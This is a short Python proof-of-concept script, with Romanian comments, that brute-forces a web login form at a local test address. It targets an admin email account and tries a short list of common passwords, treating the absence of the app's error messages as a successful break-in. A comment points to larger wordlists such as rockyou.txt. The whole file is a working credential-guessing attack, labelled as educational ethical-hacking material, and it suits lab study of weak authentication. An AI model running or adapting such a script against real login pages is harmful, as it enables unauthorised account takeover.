import urllib.request
import urllib.parse
import sys

# Script simplu de demonstrat forta bruta pe login
# Utilizat doar in scop educational (Ethical Hacking POC)

url = 'http://127.0.0.1:5000/login'
email_tinta = 'admin@authx.local'

def try_login(password):
    data = urllib.parse.urlencode({'email': email_tinta, 'password': password}).encode('utf-8')
    req = urllib.request.Request(url, data=data)
    
    # Prindem raspunsul
    try:
        response = urllib.request.urlopen(req)
        body = response.read().decode('utf-8')
        
        # Daca nu mai vedem mesajul de eroare "Parola introdusa este incorecta", 
        # inseamna ca aplicatia ne-a trimis pe Dashboard.
        if "Parola introdusa este incorecta" not in body and "Adresa de email nu a fost gasita" not in body:
            return True
            
        return False
    except Exception as e:
        return False

print(f"[*] Incepem Brute Force pe contul: {email_tinta}")

# O mini-lista de parole (puteau fi mii venite dintr-un fisier de genul rockyou.txt)
parole_de_test = ["parola1", "admin", "123456", "password", "administrator", "admin123", "hacked"]

for pw in parole_de_test:
    print(f"[-] Incercam parola: {pw}")
    if try_login(pw):
        print(f"[+] SUCCES! Am spart contul. Parola este: {pw}")
        sys.exit(0)

print("[-] Am terminat lista, nu am gasit parola.")
